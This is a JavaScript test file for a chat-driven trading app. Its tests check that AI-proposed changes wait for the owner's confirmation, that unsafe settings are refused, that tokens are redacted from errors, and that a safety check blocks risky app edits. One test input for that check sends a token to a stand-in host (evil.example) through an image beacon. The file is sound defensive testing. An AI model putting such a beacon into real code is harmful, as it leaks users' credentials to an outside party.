import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { handleMessage, handleConfirm, handleCancel, makeCard, chatPrompt, redact, main, appChange, loadChat } from "./chat.mjs";
import { checkAppChange, bumpCache } from "./appcheck.mjs";
import { DEFAULTS } from "./settings.mjs";
import { addIdea, loadIdeas, takeWatch, addWatch, ideasText } from "./owner.mjs";
import { judgePrompt } from "./agents.mjs";

// an in-memory world: answers are scripted, files are objects
function io(answers = [], over = {}) {
  const st = { settings: { ...DEFAULTS }, ideas: { ideas: [] }, requests: { watch: [], code: [] }, prompts: [], saved: {} };
  const o = {
    st,
    ask: async (p) => { st.prompts.push(p); const a = answers.shift(); return typeof a === "string" ? a : JSON.stringify(a); },
    data: () => "## Wallet\ncash 9990.91, S closed -9.1$",
    settings: () => ({ ...st.settings }), saveSettings: (s, why) => { st.settings = { ...s }; st.saved.settings = why; },
    ideas: () => JSON.parse(JSON.stringify(st.ideas)), saveIdeas: (j) => { st.ideas = j; },
    requests: () => JSON.parse(JSON.stringify(st.requests)), saveRequests: (j) => { st.requests = j; },
    quotes: async (syms) => ({ quotes: Object.fromEntries(syms.filter((s) => s !== "ZZZZ").map((s) => [s, { symbol: s, price: 100, prevClose: 98, open: 99, volume: 1e6, avgVolume: 2e6 }])) }),
    news: async (s) => [`${s} beats estimates`],
    appChange: async (d) => `✅ app changed: ${d}`,
    now: () => new Date("2026-12-05T15:00:00Z"),
    ...over,
  };
  return o;
}
const chat = () => ({ messages: [], pending: null });

test("chat: a question gets an answer from the system data; no card, nothing changed", async () => {
  const c = chat(), x = io([{ reply: "S lost $9.10, mostly fees.", need: null, proposal: null }]);
  const m = await handleMessage(c, "why did S lose?", x);
  assert.equal(m.text, "S lost $9.10, mostly fees."); assert.equal(m.card, undefined); assert.equal(c.pending, null);
  assert.deepEqual(c.messages.map((z) => z.role), ["you", "bot"]);
  assert.match(x.st.prompts[0], /S closed -9\.1\$/); assert.match(x.st.prompts[0], /OWNER'S NEW MESSAGE: why did S lose\?/);
});
test("chat: live prices and headlines are fetched when the answer needs them (one extra round)", async () => {
  const c = chat(), x = io([{ reply: "checking", need: { quotes: ["NVDA"], news: ["nvda"] } }, { reply: "NVDA is up 2.04%.", need: null, proposal: null }]);
  const m = await handleMessage(c, "how is nvda doing?", x);
  assert.equal(m.text, "NVDA is up 2.04%.");
  assert.match(x.st.prompts[1], /EXTRA DATA \(fetched now\):\nNVDA: price 100, prev close 98/); assert.match(x.st.prompts[1], /NVDA headlines: NVDA beats estimates/);
});
test("chat: a settings change becomes a card; nothing changes until Yes; Yes applies exactly the card", async () => {
  const c = chat(), x = io([{ reply: "I can lower it to 3.", proposal: { kind: "settings", trades: 3, risk: 0.25 } }]);
  const m = await handleMessage(c, "trade less please", x);
  assert.equal(m.card.title, "Change settings?"); assert.equal(m.card.detail, "risk 0.5% → 0.25% · trades a day 5 → 3"); assert.equal(m.card.status, "waiting");
  assert.equal(x.st.settings.trades, 5, "nothing changed yet");
  const done = await handleConfirm(c, m.card.id, x);
  assert.match(done.text, /✅ Settings changed/); assert.deepEqual([x.st.settings.trades, x.st.settings.risk], [3, 0.25]);
  assert.equal(x.st.saved.settings, "changed from the app chat"); assert.equal(c.messages[1].card.status, "done"); assert.equal(c.pending, null);
});
test("chat: values outside the app's buttons are refused; live trading or bigger positions cannot even be proposed", async () => {
  const c = chat(), x = io([{ reply: "ok", proposal: { kind: "settings", risk: 3 } }]);
  const m = await handleMessage(c, "risk 3%", x);
  assert.equal(m.card, undefined); assert.match(m.text, /could not prepare that change: risk: 3 is not one of 0.25, 0.5, 0.75, 1, 1.5/);
  assert.equal(makeCard({ kind: "live_trading" }, { settings: DEFAULTS, ideas: [] }), null);
  assert.equal(makeCard({ kind: "settings", maxPositionPct: 50 }, { settings: DEFAULTS, ideas: [] }), null, "only the app's settings exist");
  assert.match(chatPrompt({ text: "x", history: [], data: "", settings: DEFAULTS, ideas: [], requests: {} }), /Never propose: live trading, removing stops, raising the position-size limits \(max 50%, 30% until 20 closed trades\)/);
});
test("chat: No cancels; an old card cannot be confirmed after a newer message", async () => {
  const c = chat(), x = io([{ reply: "a", proposal: { kind: "idea", text: "prefer stocks above the 200-day" } }, { reply: "b", proposal: null }]);
  const m1 = await handleMessage(c, "idea", x);
  const no = handleCancel(c, m1.card.id); assert.match(no.text, /nothing was changed/); assert.equal(c.messages[1].card.status, "cancelled");
  const x2 = io([{ reply: "a", proposal: { kind: "idea", text: "x" } }, { reply: "b", proposal: null }]);
  const c2 = chat(); const k = await handleMessage(c2, "idea", x2); await handleMessage(c2, "never mind", x2);
  assert.equal(c2.messages[1].card.status, "expired");
  const r = await handleConfirm(c2, k.card.id, x2); assert.match(r.text, /no longer open/); assert.equal(x2.st.ideas.ideas.length, 0);
});
test("chat: stock requests, ideas, idea removal and code requests are saved after Yes", async () => {
  const c = chat(), x = io([
    { reply: "a", proposal: { kind: "watch", symbol: "nvda", note: "AI capex" } },
    { reply: "b", proposal: { kind: "idea", text: "Prefer stocks above their 200-day average in a weak market" } },
    { reply: "c", proposal: { kind: "request", text: "Add a mean-reversion agent" } }]);
  let m = await handleMessage(c, "watch nvda", x); assert.equal(m.card.title, "Add NVDA to the next morning list?");
  await handleConfirm(c, m.card.id, x); assert.deepEqual(x.st.requests.watch.map((w) => [w.symbol, w.status, w.note]), [["NVDA", "waiting", "AI capex"]]);
  m = await handleMessage(c, "an idea", x); const r = await handleConfirm(c, m.card.id, x);
  const idea = x.st.ideas.ideas[0]; assert.equal(idea.active, true); assert.match(r.text, new RegExp(idea.id));
  const x2 = io([{ reply: "d", proposal: { kind: "idea_remove", id: idea.id } }]); x2.st.ideas = x.st.ideas;
  m = await handleMessage(c, "drop that idea", x2); await handleConfirm(c, m.card.id, x2); assert.equal(x2.st.ideas.ideas[0].active, false);
  m = await handleMessage(c, "new agent", x); assert.match(m.card.detail, /check the requests/);
  await handleConfirm(c, m.card.id, x); assert.equal(x.st.requests.code[0].status, "open");
});
test("chat: a stock that does not exist cannot be requested", async () => {
  const c = chat(), x = io([{ reply: "ok", proposal: { kind: "watch", symbol: "ZZZZ" } }]);
  const m = await handleMessage(c, "watch zzzz", x);
  assert.equal(m.card, undefined); assert.match(m.text, /no quote found for ZZZZ/);
});
test("chat: an app change asks first, and is applied only after Yes", async () => {
  let called = 0;
  const c = chat(), x = io([{ reply: "I can add that.", proposal: { kind: "app", description: "Show best and worst trade in Stats" } }], { appChange: async (d) => { called++; return `✅ app changed: ${d}`; } });
  const m = await handleMessage(c, "add best/worst trade", x);
  assert.equal(m.card.title, "Change the app?"); assert.match(m.card.detail, /tested automatically before it is published, and can be undone/);
  assert.equal(called, 0, "nothing happens before Yes");
  const r = await handleConfirm(c, m.card.id, x); assert.equal(called, 1); assert.match(r.text, /app changed: Show best and worst trade/);
});
test("chat: a failed change says so and changes nothing; errors never show a token", async () => {
  const c = chat(), x = io([{ reply: "ok", proposal: { kind: "app", description: "x" } }], { appChange: async () => { throw new Error("push failed for basic eHgtYWNjZXNzLXRva2VuOmdocF9zZWNyZXQxMjM= token ghp_secret123"); } });
  const m = await handleMessage(c, "x", x);
  const r = await handleConfirm(c, m.card.id, x);
  assert.match(r.text, /❌ Not changed: push failed/); assert.equal(c.messages[1].card.status, "failed");
  assert.equal(redact("u ghp_secret123 basic eHgtYWNjZXNzLXRva2VuOmdocF9zZWNyZXQxMjM=", "ghp_secret123"), "u *** basic ***");
});
test("chat: without the APP_REPO_TOKEN secret an app change explains the setup", async () => {
  await assert.rejects(appChange("x", { token: "" }), /APP_REPO_TOKEN secret/);
});
test("chat: the run saves the conversation and always answers, even when Claude's reply is broken", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "chat-")), cwd = process.cwd();
  process.chdir(dir);
  try {
    const x = io(["not json at all"]);
    const m = await main({ IN_ACTION: "message", IN_TEXT: "hi" }, x);
    assert.match(m.text, /⚠️ Something went wrong/);
    const saved = loadChat(); assert.deepEqual(saved.messages.map((z) => z.role), ["you", "bot"]);
    const m2 = await main({ IN_ACTION: "dance" }, io()); assert.match(m2.text, /unknown action dance/);
  } finally { process.chdir(cwd); }
});

// ---------- the app-change safety check ----------
const page = (script, extra = "") => `<!DOCTYPE html><html><body>${extra}<script>${script}</script></body></html>`;
test("app check: an ordinary change passes; anything that could send data somewhere new is refused", () => {
  const before = page(`const cfg={token:""}; fetch("https://api.github.com/x"); function a(){return 1}`);
  assert.deepEqual(checkAppChange(before, page(`const cfg={token:""}; fetch("https://api.github.com/x"); function a(){return 2} function b(){return "best trade"}`)), []);
  const bad = (s) => checkAppChange(before, page(`const cfg={token:""}; fetch("https://api.github.com/x"); function a(){return 1} ${s}`));
  assert.match(bad(`new Image().src="https://evil.example/?t="+cfg.token`).join(), /new web addresses: evil.example/);
  assert.match(bad(`fetch("/x")`).join(), /more uses of fetch/);
  assert.match(bad(`navigator.sendBeacon("/x")`).join(), /sendBeacon/);
  assert.match(bad(`const t=cfg.token`).join(), /more uses of the token/);
  assert.match(bad(`eval("1")`).join(), /eval/);
  assert.match(bad(`function (`).join(), /script error/);
  assert.match(checkAppChange(before, before).join(), /nothing was changed/);
  assert.match(checkAppChange(before, "<html></html>").join(), /too much of the app was removed/);
  assert.equal(bumpCache(`const CACHE = "wallet-v23";`), `const CACHE = "wallet-v24";`);
});

// ---------- the owner's ideas and requests in trading ----------
test("owner: ideas reach the judge with their ids; the oldest is retired after 10", () => {
  const j = { ideas: [] };
  for (let i = 0; i < 11; i++) addIdea(j, `idea ${i}`, "2026-12-05");
  assert.equal(j.ideas.filter((x) => x.active).length, 10); assert.equal(j.ideas[0].active, false);
  const act = j.ideas.filter((x) => x.active);
  const p = judgePrompt({ symbol: "AAA" }, [], "bear", { stance: "NEUTRAL", reason: "r" }, "", act.slice(0, 2));
  assert.match(p, /THE OWNER'S IDEAS \(his own views on strategy; weigh them like evidence, they never replace the facts or the rules\):\n\[i\w+\] idea 1\n\[i\w+\] idea 2/);
  assert.match(p, /"idea":"the id of the owner's idea this decision mainly follows, or null"/);
  assert.doesNotMatch(judgePrompt({ symbol: "AAA" }, [], "b", { stance: "N", reason: "r" }, "", []), /OWNER'S IDEAS|"idea"/);
  assert.match(ideasText(act.slice(0, 1)), /^\[i\w+\] idea 1$/);
});
test("owner: stock requests join the morning list, at most 3 a day, each once", () => {
  const r = { watch: [], code: [] };
  for (const s of ["NVDA", "AAPL", "MSFT", "TSLA"]) addWatch(r, s, "", "2026-12-05");
  assert.throws(() => addWatch(r, "NVDA", "", "2026-12-05"), /already waiting/);
  assert.throws(() => addWatch(r, "nv da!", "", "2026-12-05"), /not a stock symbol/);
  const got = takeWatch(r, "2026-12-07", ["AAPL"]);
  assert.deepEqual(got.map((x) => x.symbol), ["NVDA", "MSFT", "TSLA"], "AAPL was already on the list, so it uses no slot");
  assert.deepEqual(r.watch.map((x) => x.status), ["added", "added", "added", "added"]);
  for (const s of ["A", "B", "C", "D"]) addWatch(r, s, "", "2026-12-08");
  assert.deepEqual(takeWatch(r, "2026-12-08", []).map((x) => x.symbol), ["A", "B", "C"], "at most 3 a day");
  assert.deepEqual(takeWatch(r, "2026-12-09", []).map((x) => x.symbol), ["D"]);
});
